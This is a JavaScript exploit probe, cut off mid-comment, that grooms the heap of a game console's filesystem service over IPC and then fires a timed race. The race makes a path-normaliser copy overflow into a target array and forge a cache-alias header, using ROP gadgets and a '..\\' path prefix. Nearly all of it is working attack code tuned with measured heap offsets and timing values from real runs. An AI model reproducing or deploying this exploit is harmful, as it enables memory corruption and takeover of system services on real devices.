/*
 * Solver probe: build N = 1 below the target array, then fire one copy at the floor aim.
 *
 * Phase 1 of llm/HEAP-SOLVER-PLAN.md. It runs the whole construction from
 * llm/HANDOFF-PLACEMENT.md (steps 0 to 6), then the solver wave: release, commit, the 64 KiB
 * content read, two guard renames and the trigger, with the aim fixed at 0x340. Unlike the production ladder it fires
 * exactly once, at the only aim that cannot cross the array for any run size.
 *
 * What the log must show, in order:
 *
 *   0 recount       free=0x3A15C0    the boot state, stable after a reboot
 *   1 conditioning  -0x1DB20         8 cmd 2 and 8 cmd 200, first-run value
 *   2 groups        -0x17250         8 groups of 59 class-13 objects
 *   2b parking      -0xAFE0          11 class-2 pages
 *   3 hole held     -0xF420          1953 class-2 objects, then released
 *   4 hold          plan-dependent   the probe caps the hold to keep 283 pages:
 *                                    341 objects here, -0x25AE60, not the fork's -0x64000
 *   5 synchronizer  -0x20            one chunk, no page
 *   5c page filled  -0xFE0           127 children in the permanent's page
 *   5d page release release=~0xCFB0   the block, the fine burst and the parking go together
 *   6 targets       ~10 x 0x1B30     then 0x328E02 at the domain cap
 *   7 wave          dose=page gate=open    a class-42 page carved in the window
 *   7 trigger       reply=0x2eec02
 *   7 readback      aliased          the header landed at 0x1400000
 *
 * Steps 1 and 4 are the two deltas that move between boots: step 1 follows the measured
 * per-object costs, step 4 follows the keep-pages the plan computes from the entry free. The
 * others are byte-exact once the entry reads 0x3A15C0.
 *
 * The dose to look for is `dose=page gate=open`, a dip between 0x1500 and 0x2100: the guards
 * must carve a fresh class-42 page inside the window, because an aim of 0x340 needs the
 * trigger's scratch to be the fifth chunk of the page the guards filled. A `dip=0xCC0` means
 * the guards were served by an older slab, so the scratch sits far from the array and the run
 * is a measured miss. The dose is a note, never a veto: the readback is the verdict, and a miss
 * at 0x340 is a short write, which is safe. A cross is impossible by construction
 * (llm/SOLVER-GUIDELINES.md, ALLOC-19).
 *
 * The trigger fires on its own clock -- the group release, its delay, then the copy -- and the
 * counter reads follow the shot. Reading before it put a payload round trip inside the window,
 * and once the wave's parked requests saturate the service's handler pool that round trip
 * costs milliseconds and lets the guards finish before the copy allocates.
 *
 * Usage: npm run send -- --entry examples/probe-solver.mjs <console-ip>
 *        npm run example:probe-solver:logs -- <console-ip>
 *
 * Every buffer address a read uses comes from a validated reply. The loader's read64 kills the
 * process on an unmapped address and V8 cannot catch it, so a single unchecked
 * `packet + reply.data` is enough to lose the game.
 */

import coreRuntime from "../src/core/runtime.mjs";
import {nulWrites} from "../src/core/helpers/wave.mjs";

const {
    allocPage,
    applyCmifContext,
    beginAllocationTracking,
    borrowThreadScheduling,
    buildRawFrame,
    call_rop,
    cloneObject,
    closeDomainObjectNow,
    closeRawThread,
    closeReservationGroup,
    closeHandle,
    cmifReply,
    createRawWorker,
    endAllocationTracking,
    F_SignalToAddress,
    F_Sleep,
    F_Tick,
    F_WaitForAddress,
    frameArgSlot,
    freeTrackedAllocations,
    GADGET_MEMCPY,
    GADGET_MEMSET,
    getMountHandle,
    IPC_SEND_DISPATCHER,
    ipcCommit,
    ipcCreateDirectory,
    ipcCreateFile,
    ipcDeleteDirectoryRecursively,
    ipcOpenFile,
    ipcStorageRead,
    write8,
    write32,
    normalizedPath,
    openContentStorage,
    openFspSession,
    openReservationGroup,
    prepPacket,
    prepareIpcStorageReadPacket,
    RAW_THREAD_STACK_SIZE,
    read8,
    read32,
    read64,
    readFrameResult,
    sendIPC,
    startRawWorker,
    ticksToUs,
    waitMs,
    waitRawThread,
    write16,
    write64,
    writeStr,
    writeXDesc,
    log
} = coreRuntime;

const PACKET_BYTES = 0x2000;
const PAGE_OBJECTS = 128;
const OBJECT_BYTES = 0x20;
const EXPECTED_PAGE_BYTES = PAGE_OBJECTS * OBJECT_BYTES;
const SETTLE_MS = 5;
/* How long the heap is given to hand its pages back, and in what steps: 20 x 50 ms. */
/*
 * Recovery is asynchronous and needs the game to run, so the wait is generous and the curve is
 * logged: one second was not enough after a run that closed fourteen hundred objects, and a
 * refusal costs a reboot. Six seconds of yielding costs nothing in a probe.
 */
const RECOVERY_ATTEMPTS = 60;
const RECOVERY_MS = 100;
/* Attempts between two points of the recovery curve in the log. */
const RECOVERY_LOG_EVERY = 10;
/* Pages that may stay missing at the end of a run and still count as recovered. */
const RECOVERY_SLACK = 0x10000;
/*
 * A full heap reads 0x3A15C0 at entry. Below this the previous run's pages have not come back
 * yet, and a groom measured against 264 pages describes a different heap entirely: the run
 * waits, then stops instead of grooming an unknown state.
 */
const ENTRY_FREE_MIN = 0x300000;
const DEVICE_OPEN_CMD = 400;
const GETENTRY_CMD = 7;
const PATH_BYTES = 0x301;
const PATH_CHARS = 0x300;
/*
 * Steps 1 and 6 both open class-51 objects on the root, and the fork prices them at 0x1DA0
 * (cmd 2) and 0x3530 (cmd 200). We measure 0x1B30 for cmd 200 and never tried cmd 2. This
 * sends both on the arena root, one command word apart, and reports the reply before it
 * trusts the cost.
 */
const HEAVY_CMD = 200;
const LIGHT_CMD = 2;

/*
 * The fork's grooming order, with our measured primitives. The counts are theirs; the
 * sizes are ours, because every class they rely on was measured on this build: cmd 400 is
 * 0x20, cmd 1200 is 0xD0, a content storage is 0x1B30.
 */
const ORDER = {
    light: 8,
    heavy: 8,
    groups: 8,
    groupObjects: 59,
    parkingPages: 11,
    holePages: 15,
    holeTail: 33,
    /*
     * The control reservation keeps the fork's permanent index, but its size is computed: the
     * burst has to hold the page P, the filling of P, and every page the target span will ask
     * for above it. Whatever the burst holds beyond P is retired before the span opens, so the
     * room the span carves is the room this count reserved, not whatever the heap happened to
     * leave. `synchronizerObjects` is therefore filled in from the plan at run time.
     */
    synchronizerObjects: 0,
    /*
     * Inside the burst's first page, not the fork's index 255. Page 1 of the burst is P; every
     * page the retire gives back is then above it, so the free block the span is carved from
     * starts at P + 0x1000 and nothing is free below it for a best-fit allocator to prefer.
     */
    synchronizerPermanent: 64,
    synchronizerFill: 127,
    targets: 15
};
/*
 * What one content storage costs in the FS heap, and the room the plan keeps above the target
 * span for the wave's own transients. Both are ours; the reference's equivalents are 0x3530 and
 * a shape calibrated on a different heap.
 */
const TARGET_BYTES_ESTIMATE = 0x1B30;
/*
 * The hold population. cmd 2 costs 0x1B48 and a session holds 499 of them (measured, the
 * 500th fails with 0xdbdabe02); 480 leaves margin. The commit's own block cache has to stay
 * free across the wave, because its 64 dirty blocks are 1 MiB of page cache: 256 pages.
 */
const BULK_OBJECT_BYTES = 0x1B48;
const BULK_OBJECT_LIMIT = 480;
/*
 * What the pipeline still needs after the hold, in pages. Measured three times: 8 pages and
 * the reservation burst dies at its 1068th object (0xdf9aba02), 91 pages and it dies at its
 * 2184th (0xdbdaba02) even though 46 pages were still free, because those pages are not
 * available to the class that wants them. 256 is the smallest value that has carried the
 * whole pipeline, and the hold it allows is the reference's own saturation scale.
 */
const GROOM_TAIL_PAGES = 256;
/* Below this the pipeline cannot finish; the hold stops the run instead of starving it. */
const GROOM_FLOOR_BYTES = 0x8000;
/* The fork hands back seven class-2 chunks between reserving the page and opening the span. */
const TARGET_PARKING_RELEASE = 7;
const MEMORY_REPORT_CMD = 1009;
const CMIF_MAGIC = 0x49434653;
const SFCO_MAGIC = 0x4F434653;
const COUNTER_COUNT = 16;
const COUNTER_BYTES = COUNTER_COUNT * 8;
const FREE_COUNTER_INDEX = 5;
const DOMAIN_HEADER = 0x10;
const DOMAIN_BOX = 0x20;
const DOMAIN_RESULT = 0x28;
const DOMAIN_OBJECT = 0x30;

export async function run() {
    note("==============================");
    note("Solver probe: construction and one shot at the floor aim");
    note("==============================");
    note("Scope: one wave per boot; the copy writes 0x13 bytes into the array on a hit.");

    const tracker = beginAllocationTracking();

    if (!tracker) {
        note("FATAL: could not initialize allocation tracking.");
        return;
    }

    let readerSession = 0;

    try {
        readerSession = openFspSession();

        if (!readerSession) {
            note("FATAL: could not open the counter session.");
            return;
        }

        const packet = allocPage(PACKET_BYTES);

        if (!packet) {
            note("FATAL: could not allocate the packet buffer.");
            return;
        }

        note("setup: reader session and packet " + hex(packet));

        const entry = sampleFree(readerSession, packet);

        if (!entry.ok) {
            note("FATAL: entry cmd 1009 " + entry.stage + " (" + entry.detail + ")");
            return;
        }

        note("entry free=" + hex(entry.free) +
            " expected page charge=" + hex(EXPECTED_PAGE_BYTES));

        /*
         * Chaining runs is what this guard is for: the heap hands its pages back late, so a
         * probe started too soon measures a state no construction can be derived from.
         */
        if (entry.free < ENTRY_FREE_MIN) {
            const settled = await reconcileHeap(readerSession, packet, ENTRY_FREE_MIN);

            if (!settled.ok) {
                note("FATAL: entry heap not recovered, free=" + hex(settled.free) +
                    " below " + hex(ENTRY_FREE_MIN) + " after " + settled.attempts +
                    " attempts, curve=" + curveText(settled) + "; reboot the console.");
                return;
            }

            note("entry heap recovered before the construction: free=" + hex(settled.free) +
                " after " + settled.attempts + " attempts, curve=" + curveText(settled));
        }

        await runGroomingPipeline(readerSession, packet);
    } finally {
        if (readerSession) {
            closeHandle(readerSession);
        }

        freeTrackedAllocations(tracker);
        endAllocationTracking(tracker);
        await log("Cleanup complete.");
    }
}

/*
 * Fire and forget. `log` belongs to the loader and writes through the game's own console, so
 * awaiting it yields the JS thread to the game loop: milliseconds, in a window measured in
 * hundreds of microseconds. One awaited line between the commit going in flight and the
 * guards being released was enough to push the release past the end of a 14 ms commit and
 * make the guards serialise. Diagnostics therefore never wait.
 */
function note(text) {
    const pending = log(text);

    if (pending && typeof pending.catch === "function") {
        pending.catch(() => {});
    }
}

/*
 * Wait for the pages the run held to come back. Closing does not return them and the counter
 * never sees them leave, but between two runs the whole heap does return, so the release is
 * deferred rather than refused. Chaining probes without a reboot depends on this, so it is
 * measured instead of assumed: read, sleep, read again, and report what came back.
 */
/* The recovery curve as a comma-separated list of hex values, for the log only. */
function curveText(result) {
    return (result && result.curve ? result.curve : []).map(value => hex(value)).join(",");
}

async function reconcileHeap(readerSession, packet, expectedFree) {
    let last = sampleFree(readerSession, packet);

    const curve = [last.ok ? last.free : 0];

    for (let attempt = 0; attempt < RECOVERY_ATTEMPTS; attempt++) {
        if (last.ok && last.free >= expectedFree) {
            return {ok: true, free: last.free, attempts: attempt, expectedFree, curve};
        }

        await waitMs(RECOVERY_MS);
        last = sampleFree(readerSession, packet);

        if ((attempt + 1) % RECOVERY_LOG_EVERY === 0) {
            curve.push(last.ok ? last.free : 0);
        }
    }

    if (last.ok) {
        curve.push(last.free);
    }

    return {
        ok: false, free: last.ok ? last.free : 0,
        attempts: RECOVERY_ATTEMPTS, expectedFree, curve
    };
}

/*
 * Force the path class to carve a fresh page, right before the target span opens. Opening a
 * file runs the same 0x301 normaliser a rename does, so six of them occupy whatever the old
 * slab still had free; the absent-path getentry then asks once more, and that request is the
 * one that carves. Sent in the flat form on a save clone, the shape that answered 0x202 here.
 */
function spawnPathSlab(packet, source) {
    const mount = getMountHandle("save");
    const handle = mount ? cloneObject(mount.handle, mount.objId) : 0;

    if (!handle) {
        return "no-session";
    }

    writeStr(source, WAVE_DIR + "/slab");

    prepPacket(packet, (4 | (1 << 16)) >>> 0, 8, [[16, CMIF_MAGIC], [24, GETENTRY_CMD]]);
    writeXDesc(packet, 8, source, PATH_BYTES);
    applyCmifContext(packet, 9);

    const transport = Number(sendIPC(handle, packet)) >>> 0;
    const result = transport === 0 ? Number(cmifReply(packet).result) >>> 0 : transport;

    closeHandle(handle);

    return "result=" + hex(result);
}

/*
 * What one target allocation did to the counter. A span still cached in its bin charges the
 * object's own chunks, about 0x1B30; a span carved from the page heap charges those chunks and
 * the pages with them. Only the second one is a block that starts where the frontier was, so
 * only the second one can be the block sitting directly above the path slab -- and reading the
 * counter after every target is the only way to know which allocation that was. Without it, a
 * hit on any other target reads as a miss.
 */
function classifyTargetCost(delta, expected) {
    if (delta === null) {
        return "?";
    }

    if (delta >= expected + 0x800) {
        return "front";
    }

    if (delta <= expected + 0x200) {
        return "cached";
    }

    return "between";
}

function hex(value) {
    return "0x" + Number(value).toString(16);
}

function failure(stage, detail) {
    return {ok: false, stage, detail};
}

/*
 * The fork's own accounting gate tolerates two transients, 0x70 and 0xB0, around
 * the expected byte count. They come from the measuring request itself, so an
 * exact match is not required to call a page a page.
 */
function parseCounterReply(packet) {
    const reply = cmifReply(packet);

    if (reply.result !== 0) {
        return failure("result", "result=" + hex(reply.result));
    }

    const start = Number(reply.data);

    if (!Number.isInteger(start) || start < DOMAIN_HEADER ||
        start + COUNTER_BYTES > PACKET_BYTES) {
        return failure("bounds", "result range " + hex(start) + ".." +
            hex(start + COUNTER_BYTES) + " outside the packet");
    }

    const counters = [];

    for (let index = 0; index < COUNTER_COUNT; index++) {
        counters.push(Number(read64(packet + BigInt(start + index * 8))));
    }

    return {ok: true, counters, start, free: counters[FREE_COUNTER_INDEX]};
}

/*
 * One cmd 1009 request per sample. The command clears its report counters, so issuing it
 * twice would throw away the low-water interval being measured.
 */
function sampleFree(session, packet) {
    prepPacket(packet, 4, 8, [[16, CMIF_MAGIC], [24, MEMORY_REPORT_CMD]]);

    const transport = Number(sendIPC(session, packet)) >>> 0;

    if (transport !== 0) {
        return failure("transport", "transport=" + hex(transport));
    }

    return parseCounterReply(packet);
}

/*
 * ConvertToDomain is a control request, so its reply boxes SFCO at the domain
 * header offset rather than at the later command box. The object id follows the
 * result word, and its offset is read from the reply, then bounds checked.
 */
function openDomainRoot(session, packet) {
    prepPacket(packet, 5, 8, [[16, CMIF_MAGIC], [24, 0], [32, 0]]);

    const transport = Number(sendIPC(session, packet)) >>> 0;

    if (transport !== 0) {
        return failure("transport", "transport=" + hex(transport));
    }

    const magic = Number(read32(packet + BigInt(DOMAIN_HEADER))) >>> 0;

    if (magic !== SFCO_MAGIC) {
        return failure("magic", "reply magic " + hex(magic) + " is not SFCO");
    }

    const reply = cmifReply(packet);

    if (reply.result !== 0) {
        return failure("result", "result=" + hex(reply.result));
    }

    const start = Number(reply.data);

    if (!Number.isInteger(start) || start < DOMAIN_HEADER ||
        start + 4 > PACKET_BYTES) {
        return failure("bounds", "root id at " + hex(start) +
            " outside the packet");
    }

    const root = Number(read32(packet + BigInt(start))) >>> 0;

    return root ? {ok: true, root} : failure("empty", "root id is zero");
}

/*
 * Open one class-2 object per page slot. A domain reply puts its SFCO box at the
 * command box offset, and the object id sits right after it, so every field is
 * read at a constant offset inside the packet we own.
 */
/*
 * One domain command on an already converted root, in the same two-level wire form as
 * `openPageChildren`: outer domain header carrying the root object, inner CMIF carrying the
 * command. A flat packet is not the same message and the server answers 0x2 or 0xc8.
 */
function openDomainCommand(session, root, command, packet) {
    prepPacket(packet, 4, 12, [
        [16, 1], [18, 0x10], [20, root],
        [32, CMIF_MAGIC], [40, command]
    ]);
    write16(packet + 0x12n, 16n);

    const transport = Number(sendIPC(session, packet)) >>> 0;

    if (transport !== 0) {
        return {ok: false, transport, result: 0xFFFFFFFF, object: 0};
    }

    const magic = Number(read32(packet + BigInt(DOMAIN_BOX))) >>> 0;

    if (magic !== SFCO_MAGIC) {
        return {ok: false, transport, result: 0xFFFFFFFF, object: 0, magic};
    }

    const result = Number(read32(packet + BigInt(DOMAIN_RESULT))) >>> 0;
    const objectCount = Number(read32(packet + BigInt(DOMAIN_HEADER))) >>> 0;
    const objectId = Number(read32(packet + BigInt(DOMAIN_OBJECT))) >>> 0;
    const ok = result === 0 && objectCount === 1 && objectId !== 0;

    return {ok, transport, result, object: objectId};
}

function openPageChildren(session, root, packet, count = PAGE_OBJECTS) {
    const objects = [];

    for (let index = 0; index < count; index++) {
        prepPacket(packet, 4, 12, [
            [16, 1], [18, 0x10], [20, root],
            [32, CMIF_MAGIC], [40, DEVICE_OPEN_CMD]
        ]);
        write16(packet + 0x12n, 16n);

        const transport = Number(sendIPC(session, packet)) >>> 0;

        if (transport !== 0) {
            return Object.assign(failure("transport", "object " + index +
                " transport=" + hex(transport)), {objects});
        }

        const magic = Number(read32(packet + BigInt(DOMAIN_BOX))) >>> 0;

        if (magic !== SFCO_MAGIC) {
            return Object.assign(failure("magic", "object " + index +
                " reply magic " + hex(magic) + " is not SFCO"), {objects});
        }

        const result = Number(read32(packet + BigInt(DOMAIN_RESULT))) >>> 0;
        const objectCount = Number(read32(packet + BigInt(DOMAIN_HEADER))) >>> 0;
        const objectId = Number(read32(packet + BigInt(DOMAIN_OBJECT))) >>> 0;

        if (result !== 0 || objectCount !== 1 || !objectId) {
            return Object.assign(failure("open", "object " + index + " result=" + hex(result) +
                " count=" + objectCount + " id=" + hex(objectId)), {objects});
        }

        objects.push(objectId);
    }

    return {ok: true, objects};
}

function closeChildren(session, objects, packet) {
    let failures = 0;

    for (const objectId of objects) {
        if (closeDomainObjectNow(session, objectId, packet) !== 0) {
            failures++;
        }
    }

    return failures;
}

/*
 * One cycle owns its domain session, the way the reserve-and-release arms that
 * already passed on this build do it. Reusing one session across cycles left the
 * domain table state of a cycle visible to the next one, which no earlier run
 * ever measured.
 */
function createArena(packet) {
    const session = openFspSession();

    if (!session) {
        return null;
    }

    const root = openDomainRoot(session, packet);

    if (!root.ok) {
        closeHandle(session);
        return null;
    }

    return {session, root: root.root};
}

/*
 * Several roots, each on its own fsp-srv session. The fork's saturation spreads its objects
 * over more than the ten slots one domain root accepts, so the probe needs the same capacity.
 * A failed root closes the sessions already opened instead of leaking them.
 */
function openBurst(arena, packet, count) {
    const page = openPageChildren(arena.session, arena.root, packet, count);

    if (!page.ok) {
        /*
         * A burst that dies half way leaves its objects open. On a table this close to its
         * cap that is a hundred pages of leak, and the next run enters on a heap it never
         * chose, so the partial list travels back with the failure.
         */
        const opened = page.objects ? page.objects.slice() : [];

        if (opened.length > 0) {
            closeChildren(arena.session, opened, packet);
        }

        return {ok: false, detail: "burst open " + page.detail + " released=" + opened.length};
    }

    return {ok: true, session: arena.session, root: arena.root, objects: page.objects};
}

function releaseBurst(burst, packet) {
    if (!burst || !burst.ok) {
        return 0;
    }

    return closeChildren(burst.session, burst.objects, packet);
}

function describeStep(label, before, after, remark) {
    const delta = before.ok && after.ok ? after.free - before.free : null;

    return label +
        " free=" + (after.ok ? hex(after.free) : "read-error") +
        " delta=" + (delta === null ? "?" : hex(delta)) +
        (remark ? " " + remark : "");
}

function signedHex(value) {
    if (!Number.isFinite(value)) {
        return "?";
    }

    if (value < 0) {
        return "-" + hex(-value);
    }

    return hex(value);
}

// ----- Placement wave (step 7) -----

/*
 * The wave the fork fires after its grooming, on the heap steps 1 to 6 just shaped.
 *
 * A rename of two 0x301 paths holds two class-42 chunks for the length of its handler, so two
 * renames in flight are the dose: 0xCC0 when both handlers are parked together, 0x660 when the
 * second one only starts after the first returned. A class-42 slab that has no free chunk left
 * answers with a whole page instead, and then the window reads 0x1000, not the dose. Every path
 * is absent, so the request allocates and frees its chunks, answers 0x202, and writes nothing.
 *
 * Step 5d measured the release: closing the 128 chunks of the block returns nothing, and the
 * next allocation is what hands the page back. That is why the kick runs before the baseline
 * read: the +0x1000 of the return must not sit in the window the guards are measured in.
 *
 * One gate starts four workers built before the pipeline ran: the commit, the two renames at
 * 0 us and 50 us, and the trigger. The payload watches the guards' start and done bytes from
 * its own thread, so a start posed and a done unset is the witness that a handler still holds
 * its chunks; the trigger's worker then reads the counter twice, parks on its accounting gate,
 * and fires only when the payload's band check accepts the dose.
 */

const WAVE_DIR = "/NS2_PLACE";
const RENAME_CMD = 5;
/*
 * Scheduling, measured on 2026-12-06. Giving each role its own priority step (guard0 above
 * guard1 above the trigger) makes a single core issue the two sends one after the other, and
 * the server then serves them sequentially: 0x660 on every run with no spread, 0x990 on five
 * runs out of six with a 50 us spread. Equal priority and 50 us is the only setting that read
 * the full 0xCC0, three runs out of three. Ordering is not what the dose needs; simultaneous
 * arrival is.
 */
/*
 * Every role runs at the borrowed base priority. Spreading nine roles over nine levels starved
 * all of them: launched at base+0..base+8, not one reached its send and the wave never ran
 * (2026-12-07). The base is the only level proven on this console, and the order inside it is
 * the launch order, which is the order the roles are pushed below.
 *
 * The trigger's position no longer depends on being above the guards: it is launched last but
 * its delay is short enough to leave before the first rename returns, which is what parked=4/4
 * measures.
 */
const WAVE_ORDERED_PRIORITIES = false;
const WAVE_PRIORITY_STEP = WAVE_ORDERED_PRIORITIES ? 1 : 0;
const TRIGGER_PRIORITY = 0;
const GUARD_PRIORITY_BASE = 0;
/*
 * Four renames, released together. Two take exactly the five chunks still free in the class-42
 * slab the wave inherits, so the next two carve a fresh slab: two chunks each fill its first
 * four, and the trigger's copy is the fifth. Eight path chunks live at once is also the shape
 * production reads, `dose=4/4(8ch)`.
 *
 * No delays: a sleep inside a pinned worker does not wake in order of its value (measured
 * 2026-12-07: the guards at 0 and 100 us were still in the service while those at 50 and 150 had
 * returned), so simultaneous release is the only way to have all four in flight at once.
 *
 * The first two clone at arm time, the last two when the wave launches: four extra domain
 * objects held across the construction pushed step 6's six opens past the domain table and
 * killed the payload right after 6a.
 */
const GUARD_DELAYS_NS = [0n, 0n, 0n, 0n];
const GUARDS_CLONED_EARLY = 2;
const WAVE_GUARDS = GUARD_DELAYS_NS.length;
/* Snapshots of the two completion bytes while the handlers come in. */
/*
 * The trigger fires 200 us after the guard gate, on the worker's own sleep, so its request
 * reaches the server while both guard handlers still hold their chunks. The window was
 * measured at 130 us for the two done bytes to fall back to 0, which is why the first draft's
 * 80 us was too early: the trigger's own counter reads then landed before the guards had
 * allocated. This is the knob to sweep if the trigger's own charge reads zero.
 */
/*
 * The trigger fires on a fact, not on a clock: it waits for the flag each guard raises just
 * before its send, so its copy leaves within microseconds of the fourth one rather than after a
 * delay nobody can tune. Production gates its trigger the same way.
 */
/*
 * The commit, which the fork and the production both run: its dirty blocks make the save-wide
 * mutex held for milliseconds, so the two guard handlers park with their buffers allocated
 * instead of racing. Without it the dose is an arrival race (0xCC0 five runs out of six, then
 * 0x990 or 0x660 when the sends drift apart).
 */
const RUN_COMMIT = true;
const COMMIT_CMD = 10;
/*
 * The charge is one IFile::Write, sent from a worker so it is still on the medium when the
 * guards queue. Production writes 7 MiB that way (src/core/ipc/scratch.js, config
 * DIRTY_FILE_SIZE) because its commit is what holds the save; here the write itself is what
 * holds it, and 7 MiB measured 58 ms against a window of about five. One MiB measures 11 ms,
 * which still covers the release lead, the guard renames and the trigger, and it leaves 6 MiB
 * of heap and most of the mount's ~8 MiB dirty cap free.
 */
const COMMIT_FILE_BYTES = 0x100000;
const COMMIT_PATH = WAVE_DIR + "/commit";
const GATE_COMMIT_RELEASE = 0x420;
const GATE_COMMIT_LAUNCHED = 0x428;
/* Production's W1: a 64 KiB read on the content storage, in flight with the commit. */
const GATE_LOAD_RELEASE = 0x430;
const GATE_LOAD_LAUNCHED = 0x438;
const START_LOAD = 0x568;
const DONE_LOAD = 0x570;
/*
 * The load that has to be in flight when the guards arrive is the 7 MiB write itself. Measured
 * from the payload it takes 59 ms and is flushed by the time it returns, so the commit finds
 * nothing and the guards never wait. Sent from a worker, the same request is still on the
 * medium when the renames queue, which is the only operation this mount has been seen to hold
 * that long.
 */
const GATE_CHARGE_RELEASE = 0x440;
const GATE_CHARGE_LAUNCHED = 0x448;
const START_CHARGE = 0x578;
const DONE_CHARGE = 0x580;
const LOAD_READ_BYTES = 0x10000;
const START_COMMIT = 0x530;
const DONE_COMMIT = 0x538;
/*
 * The lead between the commit going in flight and the guards being released. It has to sit
 * inside the commit's window, and ours is short: measured with the guards' state as the
 * witness, a 2 ms lead lands after the commit has already returned, and the guards serialise
 * (re-confirmed 2026-12-07: parked=1/4 with the 2 ms constant, log 20261207-194459-917Z).
 * 200 us is the value the guard-dose probe settled on for this console, and the constant now
 * carries it.
 */
const RELEASE_LEAD_NS = 200000n;
/*
 * The fork's trigger path, read from `fieldPayload` in its `stage2-cache-channel.cjs`: the
 * buffer is `aim + tail + 1` bytes, the `..\` prefix sits at 0, and the forged descriptor
 * header sits at offset `aim` *inside* the path. The aim is a distance between the buffer and
 * the array, not a copy length.
 */
/*
 * The aim, and the length it forces on the path. A page of 0x330 chunks holds five of them
 * (5 x 0x330 = 0xFF0, 0x10 left over), so the trigger's copy is the fifth chunk of the page the
 * guards filled, at 0xCC0, and its tail at 0x340 lands exactly on P + 0x1000: the first byte of
 * the target span. 0x340 = 0x1000 - 4 x 0x330. The trigger's copy is in the guards' class even
 * though its path is longer, because the normaliser always allocates the same 0x301 scratch.
 */
/*
 * Six, the value the page-carving runs used: 0x1d20 (page + four chunks + transient) and
 * 0x16c0. Nine changed nothing, because the fills are transient and only the request after
 * them decides whether the slab carves. Six it is, so the configuration matches the one whose
 * dose is known.
 */
const SCRATCH_FILL = 6;
const TRIGGER_AIM = 0x340;
const TRIGGER_HEADER_BYTES = 0x12;
const TRIGGER_PATH_BYTES = TRIGGER_AIM + TRIGGER_HEADER_BYTES + 1;

/*
 * The production header, verbatim from config.CACHE_ALIAS_PREFIX: the entry's logical offset
 * (0x01400000 little-endian), the range, the data flag and the NUL that leaves the entry clean.
 * A zero byte ends the path, so the copy cannot carry them; the buffer holds 0x42 where a zero
 * belongs and each copy's own NUL terminator writes it, one byte per request, longest first.
 */
const TRIGGER_ALIAS_PREFIX = [
    0x00, 0x00, 0x40, 0x01, 0x00, 0x00, 0x00, 0x00,
    0x41, 0x41, 0x41, 0x41, 0x41, 0x41, 0x41, 0x41,
    0x01, 0x00
];
const ALIAS_OFFSET = 0x1400000;
const READBACK_BYTES = 16;
const GATE_GROUP_RELEASED = 0x400;
const DONE_GUARD_BASE = 0x500;
const DONE_TRIGGER = 0x528;
const START_TRIGGER = 0x550;

/*
 * The commit's frame steps. Two ticks bracket the send, and the frame stores every step's
 * return value, so the commit is timed from the inside instead of from the payload's polling
 * slice, which a one or two millisecond empty commit is short enough to hide in.
 */
const COMMIT_TICK_BEFORE = 3;
const COMMIT_SEND_STEP = 4;
const COMMIT_TICK_AFTER = 5;
/* The load and charge frames have the same shape, so their ticks sit at the same indices. */
const LOAD_TICK_BEFORE = COMMIT_TICK_BEFORE;
const LOAD_SEND_STEP = COMMIT_SEND_STEP;
const LOAD_TICK_AFTER = COMMIT_TICK_AFTER;
const CHARGE_TICK_BEFORE = COMMIT_TICK_BEFORE;
const CHARGE_SEND_STEP = COMMIT_SEND_STEP;
const CHARGE_TICK_AFTER = COMMIT_TICK_AFTER;

/* Set right before a guard's send, so "not finished" and "not started" stay distinct. */
const START_GUARD_BASE = 0x590;
/* Raised by each guard just before its send, so the payload can see all four in flight. */
const GATE_GUARD_LAUNCHED_BASE = 0x5c0;
/*
 * The payload raises this once those four bytes read 1, and the trigger waits on it. The trigger
 * cannot wait on the guard bytes themselves: F_WaitForAddress is an event wait, it returns when
 * the address changes, not when it already holds the value. The trigger starts after the guards,
 * so by then all four are set and it would block until its 5 s timeout (measured 2026-12-07).
 */
const FIRE_GATE = 0x5e0;
/* Poll step and bound for the four launch bytes: 20 us, so the copy leaves that soon after. */
const FIRE_POLL_NS = 20000n;
const FIRE_POLL_SLICES = 100;
/*
 * The pad: one CreateFile, a write, so it parks behind the charge like a rename but takes a
 * single path chunk. Four renames hold eight, which is the five chunks of the inherited slab
 * plus three of a fresh page: the trigger then takes that page's fourth chunk and misses
 * (measured 2026-12-07, post=0x1cf0). The pad's ninth chunk leaves the page's fifth for the
 * trigger, which is d = 0x340.
 */
const GATE_PAD_RELEASE = 0x600;
const START_PAD = 0x608;
const DONE_PAD = 0x610;
const PAD_SEND_STEP = 2;
const PAD_LEAD_NS = 50000n;
const WAVE_SETTLE_NS = 2000000n;
/*
 * The reference's releaseSettleDelayNs, in milliseconds, spent by yielding to the game loop
 * rather than sleeping the thread. Measured: a kernel sleep of 8 ms leaves the counter at
 * exactly the same value, while yielding for 5 ms let the 0x1000 appear. The wait is followed
 * by a second, identical one as a control, so a rise caused by the game's own churn cannot be
 * mistaken for our page coming back.
 */
const RELEASE_SETTLE_MS = 40;
const RELEASE_CONTROL_MS = 20;
const WAVE_SLICE_NS = 200000n;
const WAVE_SLICES = 400;
/* Two class-42 chunks per rename. The probe measured 0x640 for one, the model says 0x660. */
/* A fresh class-42 slab costs its whole page, which no chunk reading can see through. */
/* The band the payload accepts: the four chunks, plus the accounting request's own noise. */
/*
 * Two signatures, both meaningful, so the gate accepts either.
 *
 * An existing path slab charges its chunks only: four of them are 0xCC0, and the request's own
 * transient moves that between 0xBC0 and 0xE00. A slab carved inside the window charges its
 * page as well: 0x1000 + 0xCC0 = 0x1CC0, and measured anywhere from 0x16C0 to 0x1D20 as the
 * commit's buffer churn shifts underneath. Neither window admits a three-chunk dose (0x990)
 * nor an untouched page, and the commit's own 32 KiB transient is far above both.
 */
/*
 * One band, and it requires a page carve: 0x16c0 is a page plus one rename's chunks plus a
 * transient, 0x1d20 a page plus four chunks plus one. Four chunks without a page (0xCC0) means
 * the trigger's scratch sits in an old slab, where an aim of 0x340 cannot reach anything, so
 * firing there spends a run for nothing. The band does not create determinism; it declines the
 * runs where the state is already known to be wrong.
 */
const GATE_BANDS = [[0x1500, 0x2100]];

function waveWait(address) {
    return {fn: F_WaitForAddress, args: [address, 0n, 1n, 5000000000n]};
}

function waveSleep(ns) {
    return {fn: F_Sleep, args: [BigInt(ns), 0n, 0n, 0n]};
}

function waveSend(packet) {
    return {fn: IPC_SEND_DISPATCHER, args: [0n, packet, 0x1000n, 0n]};
}

/* Samples the system tick, so a send can be timed from inside its own frame. */
function waveTick() {
    return {fn: F_Tick, args: [0n, 0n, 0n, 0n]};
}


function waveMarkDone(address) {
    return {fn: GADGET_MEMSET, args: [address, 1n, 1n, 0n]};
}

/*
 * The fork's guard request, in the shape the production wave sends from a raw thread: two
 * 0x301 X descriptors and a CMIF context, which is what a type-4 send needs to come back.
 * `buildDomainRenamePacket` on the other side boxes the same request in a domain header; both
